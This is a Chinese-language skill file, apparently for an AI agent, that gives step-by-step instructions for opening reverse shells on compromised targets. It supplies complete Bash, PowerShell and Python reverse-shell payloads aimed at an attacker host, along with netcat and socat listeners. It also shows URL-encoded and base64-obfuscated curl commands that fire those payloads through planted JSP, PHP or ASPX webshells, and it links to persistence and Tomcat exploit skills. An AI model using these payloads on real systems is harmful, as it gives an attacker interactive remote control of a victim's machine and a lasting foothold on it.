---
name: verify_reverse_shell
description: 在确认目标可出网后，通过发送反弹Shell命令并在攻击机监听端口接收连接，验证漏洞利用成功并建立持久命令通道
---

# 反弹Shell验证

## 功能

通过反弹Shell连接验证漏洞利用成功，并建立可交互的命令通道。

## 平台兼容性说明

> **⚠️ 重要提示**：请根据目标操作系统选择对应的反弹Shell命令。Linux/Unix系统使用 Bash/Python 命令，Windows系统使用 PowerShell 命令。
>
> | 目标平台 | 推荐命令 |
> |---------|---------|
> | Linux/Unix | Bash、Python |
> | Windows | PowerShell |

## 前置条件

- 目标可出网（能连接到攻击机）
- 攻击机监听端口可达

## 攻击机监听

### Linux/macOS

```bash
# 使用nc监听
nc -lvnp 4444

# 使用socat监听
socat TCP-LISTEN:4444,fork,reuseaddr -
```

### Windows

```powershell
# 安装 ncat (使用 Chocolatey)
choco install ncat

# 或从官网下载: https://nmap.org/ncat/

# 使用 ncat 监听
ncat -lvnp 4444
```

## 目标反弹Shell

### Bash反弹 (Linux)

```bash
bash -c 'bash -i >& /dev/tcp/{attacker_ip}/4444 0>&1'
```

### PowerShell反弹 (Windows)

```powershell
powershell -NoP -NonI -W Hidden -Exec Bypass -Command "
$client = New-Object System.Net.Sockets.TCPClient('{attacker_ip}',4444);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);
    $sendback = (iex $data 2>&1 | Out-String );
    $sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
    $stream.Write($sendbyte,0,$sendbyte.Length);
    $stream.Flush()
};
$client.Close()"
```

### Python反弹

**Linux版本：**
```python
python -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('{attacker_ip}',4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/sh','-i'])"
```

**Windows版本（使用 cmd.exe）：**
```python
python -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('{attacker_ip}',4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['cmd.exe','/c','powershell'])"
```

## 通过WebShell触发反弹Shell

当已拥有WebShell（如JSP/PHP）时，通过WebShell执行反弹命令：

### 步骤1: 攻击机监听
```bash
# Linux/macOS
nc -lvnp 4444

# Windows
ncat -lvnp 4444
```

### 步骤2: 通过WebShell触发反弹

**Linux目标 - URL编码后执行**（避免特殊字符问题）：
```bash
# Bash反弹命令
# 原始: bash -c 'bash -i >& /dev/tcp/{attacker_ip}/4444 0>&1'
# URL编码后:
curl "http://{target_ip}:8080/shell.jsp?cmd=bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F{attacker_ip}%2F4444%200%3E%261%27"
```

**Windows目标 - PowerShell执行：**
```powershell
# URL编码后的PowerShell反弹命令
curl "http://{target_ip}:8080/shell.aspx?cmd=powershell%20-NoP%20-NonI%20-W%20Hidden%20-Exec%20Bypass%20-Command%20%22%24client%20%3D%20New-Object%20System.Net.Sockets.TCPClient%28%27{attacker_ip}%27%2C4444%29%3B%24stream%20%3D%20%24client.GetStream%28%29%3B%5Bbyte%5B%5D%5D%24bytes%20%3D%200..65535%7C%25%7B0%7D%3Bwhile%28%28%24i%20%3D%20%24stream.Read%28%24bytes%2C%200%2C%20%24bytes.Length%29%29%20-ne%200%29%7B%24data%20%3D%20%28New-Object%20-TypeName%20System.Text.ASCIIEncoding%29.GetString%28%24bytes%2C0%2C%24i%29%3B%24sendback%20%3D%20%28iex%20%24data%202%3E%261%20%7C%20Out-String%20%29%3B%24sendback2%20%3D%20%24sendback%20%2B%20%27PS%20%27%20%2B%20%28pwd%29.Path%20%2B%20%27%3E%20%27%3B%24sendbyte%20%3D%20%28%5Btext.encoding%5D%3A%3AASCII%29.GetBytes%28%24sendback2%29%3B%24stream.Write%28%24sendbyte%2C0%2C%24sendbyte.Length%29%3B%24stream.Flush%28%29%7D%3B%24client.Close%28%29%22"
```

**或使用编码绕过**（推荐）：
```bash
# Base64编码反弹命令 (Linux)
echo "bash -i >& /dev/tcp/{attacker_ip}/4444 0>&1" | base64
# 输出: YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjUuMi80NDQ0IDA+JjE=

# 通过WebShell执行解码后的命令
curl "http://{target_ip}:8080/shell.jsp?cmd=echo%20YmFzaCAtaSA%2BJiAvZGV2L3RjcC8xOTIuMTY4LjUuMi80NDQ0IDA%2BJjE%3D%20%7C%20base64%20-d%20%7C%20bash"
```

### 适用场景

| 已有条件 | 目标平台 | 触发方式 |
|---------|---------|---------|
| JSP WebShell (Tomcat) | Linux | `?cmd=bash -c 'bash -i >& /dev/tcp/IP/PORT 0>&1'` |
| JSP WebShell (Tomcat) | Windows | `?cmd=powershell -NoP ...` |
| PHP WebShell | Linux | `?cmd=system('bash -i >& /dev/tcp/IP/PORT 0>&1');` |
| PHP WebShell | Windows | `?cmd=system('powershell -NoP ...');` |
| 命令执行漏洞 | Linux | 直接执行Bash反弹命令 |
| 命令执行漏洞 | Windows | 直接执行PowerShell反弹命令 |

## 验证成功标志

- 攻击机收到连接
- 可交互执行命令
- 返回命令执行结果

## 关联Skill

- `persistence_cron`: 结合cron维持连接
- `tomcat_cve_2017_12615_put_rce`: 通过JSP WebShell触发反弹
- `webshell_deploy`: WebShell管理
